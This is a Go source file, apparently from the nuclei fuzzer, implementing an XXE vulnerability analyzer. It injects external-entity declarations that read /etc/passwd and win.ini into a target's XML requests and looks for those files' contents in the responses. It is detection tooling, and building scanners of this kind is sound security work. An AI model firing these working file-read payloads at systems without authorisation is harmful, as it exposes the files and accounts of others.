// Package xxe implements an XML external entity (XXE) injection analyzer for
// the fuzzer.
//
// The analyzer sends XML documents that declare an external entity, and reports
// a hit when the response carries the contents of a well-known local file. That
// is the only proof the entity was resolved: a parser that refuses the document,
// and one that resolves the declaration but has entity loading turned off, both
// answer with an error, and the errors name the same file. Detection is in-band
// only — the evidence is read from the response, not from an out-of-band
// callback — so it needs nothing on the target side and a local server is enough
// to test it.
package xxe

import (
	"errors"
	"net/url"
	"strconv"
	"strings"

	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/analyzers"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/component"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/dataformat"
	"github.com/projectdiscovery/nuclei/v3/pkg/utils/httpbody"
)

const analyzerName = "xxe"

// errNoRootElement is returned when a probe cannot be placed in the document the
// request already carries.
var errNoRootElement = errors.New("the body holds no element to declare an entity for")

// errNoValueInBody is returned when the document the request carries does not
// hold the value the probe would replace.
var errNoValueInBody = errors.New("the document does not carry the value the fuzzer selected")

// Analyzer implements the analyzers.Analyzer interface for XXE.
type Analyzer struct{}

var _ analyzers.Analyzer = &Analyzer{}

func init() {
	analyzers.RegisterAnalyzer(analyzerName, &Analyzer{})
}

func (a *Analyzer) Name() string {
	return analyzerName
}

func (a *Analyzer) ApplyInitialTransformation(data string, params map[string]interface{}) string {
	return analyzers.ApplyPayloadTransformations(data)
}

// probe is one external entity, with the two shapes it is delivered in.
//
// A body that already holds an XML document keeps the target's own structure:
// the entity reference goes in the fuzzed field and the declaration is inserted
// after the XML declaration, so an application that reads one field still finds
// it. In every other position the target builds its own document around the
// value, so the value is the document.
type probe struct {
	// entity is the URI the document names, so a response can be tied to the
	// document that asked for it.
	entity string
	// field is the value put in the fuzzed field of the target's own document.
	field string
	// declaration is the DOCTYPE body inserted after the XML declaration.
	declaration string
	// document is the whole document, sent where the target builds its own.
	document string
}

// probes are the documents the analyzer sends. Each reads a local file that
// exists on most systems, so the response itself carries the proof.
var probes = []probe{
	{
		entity:      "file:///etc/passwd",
		field:       "&xxe;",
		declaration: `<!ENTITY xxe SYSTEM "file:///etc/passwd">`,
		document:    `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`,
	},
	{
		entity:      "file:///c:/windows/win.ini",
		field:       "&xxe;",
		declaration: `<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">`,
		document:    `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><r>&xxe;</r>`,
	},
}

// fileMarkers are strings that only appear when a local file was read into the
// response: the passwd database and the Windows INI file the probes ask for.
var fileMarkers = []string{
	"root:x:0:0:",
	"root:*:0:0:",
	"daemon:x:1:1:",
	"; for 16-bit app support",
	"[fonts]",
	"[extensions]",
}

// MatchXXE reports the evidence that an external entity was resolved into the
// response, and whether the response carries any. It is exported and pure for
// unit-testing without a network.
//
// A parser error is not evidence. libxml2 prints `failed to load external
// entity "file:///etc/passwd"` both when it tried to read the file and when the
// loader is turned off (`libxml_disable_entity_loader(true)` in PHP), and a
// hardened endpoint that shows warnings would then read as a finding. Only a
// file that came back can tell the two apart.
func MatchXXE(body string) (string, bool) {
	if body == "" {
		return "", false
	}
	for _, marker := range fileMarkers {
		if strings.Contains(body, marker) {
			return "a local file was read into the response (" + strconv.Quote(marker) + ")", true
		}
	}
	return "", false
}

// Analyze sends XXE documents and reports whether the response carries a file an
// external entity asked for.
func (a *Analyzer) Analyze(options *analyzers.Options) (bool, string, error) {
	if options == nil || options.FuzzGenerated.Component == nil || options.HttpClient == nil {
		return false, "", nil
	}
	gr := options.FuzzGenerated

	defer func() {
		_ = gr.Component.SetValue(gr.Key, gr.OriginalValue)
	}()

	// A response that already carries a file marker before any document was sent
	// says nothing about this request: the page may hold a copy of the file for
	// its own reasons.
	baselineBody, err := analyzers.SendValueAndReadBody(options, gr.OriginalValue)
	if err != nil {
		return false, "", err
	}
	if _, matched := MatchXXE(baselineBody); matched {
		return false, "", nil
	}

	for _, p := range probes {
		body, err := a.send(options, p)
		if err != nil {
			// a probe the request cannot carry, or one that times out, must not
			// end the analysis: another probe may still be the one that lands
			continue
		}
		if evidence, matched := MatchXXE(body); matched {
			return true, "xxe: " + evidence + " via the entity " + strconv.Quote(p.entity), nil
		}
	}
	return false, "", nil
}

// send delivers one probe in the request and returns the response body.
func (a *Analyzer) send(options *analyzers.Options, p probe) (string, error) {
	gr := options.FuzzGenerated
	if isXMLBody(gr) && gr.Key != "" && holdsXMLDocument(gr) {
		return a.sendInTheDocument(options, p)
	}
	// every other position carries the document as the value. A component whose
	// encoder writes a value as it stands — a form, a query, a cookie — needs the
	// document escaped first, or the target splits it at the ampersand of the
	// entity reference and never sees a whole document.
	value := p.document
	if writesValueAsItStands(gr) {
		value = url.QueryEscape(p.document)
	}
	return analyzers.SendValueAndReadBody(options, value)
}

// sendInTheDocument puts the entity reference in the field of the document the
// request already carries, and inserts the declaration after its XML
// declaration.
//
// The edit is made on the bytes the request carries rather than through the body
// component's encoder. The encoder rebuilds the document from its parsed fields:
// it writes the whole document under a fixed `doc` root, and a nested field as an
// element named `stockCheck.productId`, so an application that reads
// `stockCheck.productId` of its own `<stockCheck>` document no longer finds it.
// A document replaced whole with a probe of the analyzer's own making has the
// same problem from the other side: the application has no field to read, so the
// file it reads never reaches the response.
func (a *Analyzer) sendInTheDocument(options *analyzers.Options, p probe) (string, error) {
	gr := options.FuzzGenerated
	raw, err := httpbody.View(gr.Request)
	if err != nil {
		return "", err
	}
	body, err := replaceValue(string(raw), gr.OriginalValue, p.field)
	if err != nil {
		return "", err
	}
	document, ok := withDeclaration(body, p.declaration)
	if !ok {
		return "", errNoRootElement
	}
	cloned := gr.Request.Clone(gr.Request.Context())
	httpbody.SetString(cloned, document)
	cloned.Header.Set("Content-Length", strconv.Itoa(len(document)))
	options.RateLimit()
	_, response, err := analyzers.DoAndReadBodyWithin(options.HttpClient, cloned, options.ProbeTimeout)
	return response, err
}

// replaceValue returns document with every occurrence of the fuzzed value
// replaced by value. The value is looked for in the form an XML document holds
// it, escaped or as it stands.
func replaceValue(document, original, value string) (string, error) {
	if original == "" {
		return "", errNoValueInBody
	}
	for _, form := range []string{escapeXMLText(original), original} {
		if strings.Contains(document, form) {
			return strings.ReplaceAll(document, form, value), nil
		}
	}
	return "", errNoValueInBody
}

// escapeXMLText returns text escaped as XML element content and attribute values
// hold it.
func escapeXMLText(text string) string {
	replacer := strings.NewReplacer(
		"&", "&amp;",
		"<", "&lt;",
		">", "&gt;",
		`"`, "&quot;",
		"'", "&apos;",
	)
	return replacer.Replace(text)
}

// withDeclaration inserts a DOCTYPE holding declaration after the XML
// declaration of document, naming the document's own root element, and reports
// false when the body holds no element to declare it for. A document that
// already declares a DOCTYPE keeps it: a second one is not well-formed, and
// rewriting the one the application sent changes what it parses.
func withDeclaration(document, declaration string) (string, bool) {
	rest := strings.TrimLeft(document, " \t\r\n")
	offset := len(document) - len(rest)
	if strings.HasPrefix(rest, "<?xml") {
		end := strings.Index(rest, "?>")
		if end < 0 {
			return "", false
		}
		offset += end + 2
	}
	root, hasDoctype, ok := rootElementName(document[offset:])
	if !ok || hasDoctype {
		return "", false
	}
	return document[:offset] + "<!DOCTYPE " + root + " [" + declaration + "]>" + document[offset:], true
}

// rootElementName returns the name of the first element in markup, skipping
// comments, processing instructions and a DOCTYPE, and reports whether a DOCTYPE
// was among them.
func rootElementName(markup string) (string, bool, bool) {
	hasDoctype := false
	for i := 0; i < len(markup); {
		lt := strings.IndexByte(markup[i:], '<')
		if lt < 0 {
			return "", hasDoctype, false
		}
		i += lt
		if i+1 >= len(markup) {
			return "", hasDoctype, false
		}
		switch markup[i+1] {
		case '?', '!':
			if strings.HasPrefix(markup[i:], "<!DOCTYPE") {
				hasDoctype = true
			}
			end := strings.IndexByte(markup[i:], '>')
			if end < 0 {
				return "", hasDoctype, false
			}
			i += end + 1
			continue
		}
		end := i + 1
		for end < len(markup) && isNameByte(markup[end]) {
			end++
		}
		if end == i+1 {
			return "", hasDoctype, false
		}
		return markup[i+1 : end], hasDoctype, true
	}
	return "", hasDoctype, false
}

// isNameByte reports whether b can be part of an XML element name.
func isNameByte(b byte) bool {
	switch {
	case b >= 'a' && b <= 'z', b >= 'A' && b <= 'Z', b >= '0' && b <= '9':
		return true
	}
	return strings.IndexByte("_-.:", b) >= 0
}

// dataFormatReporter is implemented by a component that knows which encoder its
// values are written back with.
type dataFormatReporter interface {
	DataFormat() string
}

// writesValueAsItStands reports whether the fuzzed component's encoder writes a
// value without escaping it, which is the case for a form body and for a query
// or a cookie, whose values are form-encoded.
//
// The component's own choice decides it: a body it parsed as JSON or XML is
// escaped by that encoder, so escaping the document here first would send
// "%3C%3Fxml" as the value.
func writesValueAsItStands(gr fuzz.GeneratedRequest) bool {
	if gr.Component == nil {
		return false
	}
	switch gr.Component.Name() {
	case component.RequestQueryComponent, component.RequestCookieComponent:
		return true
	case component.RequestBodyComponent:
		reporter, ok := gr.Component.(dataFormatReporter)
		return ok && reporter.DataFormat() == dataformat.FormDataFormat
	}
	return false
}

// holdsXMLDocument reports whether the component parsed the body into an XML
// document whose field can be replaced. A body the component could not parse is
// carried whole instead.
func holdsXMLDocument(gr fuzz.GeneratedRequest) bool {
	reporter, ok := gr.Component.(dataFormatReporter)
	return ok && reporter.DataFormat() == dataformat.XMLDataFormat
}

// isXMLBody reports whether the fuzzed component is a body that holds an XML
// document, which is the one case where the document, rather than a field of it,
// is what the request carries.
func isXMLBody(gr fuzz.GeneratedRequest) bool {
	if gr.Component == nil || gr.Component.Name() != component.RequestBodyComponent || gr.Request == nil {
		return false
	}
	declared := gr.Request.Header.Get("Content-Type")
	if strings.Contains(strings.ToLower(declared), "xml") {
		return true
	}
	// a body the request declares as something else is left to that type: an
	// endpoint written for text/plain can reject a document sent as XML, and the
	// declared type and body are the target's own
	if strings.TrimSpace(declared) != "" {
		return false
	}
	body, err := httpbody.View(gr.Request)
	if err != nil {
		return false
	}
	trimmed := strings.TrimSpace(string(body))
	return strings.HasPrefix(trimmed, "<?xml") || strings.HasPrefix(trimmed, "<!DOCTYPE") ||
		(strings.HasPrefix(trimmed, "<") && strings.HasSuffix(trimmed, ">"))
}
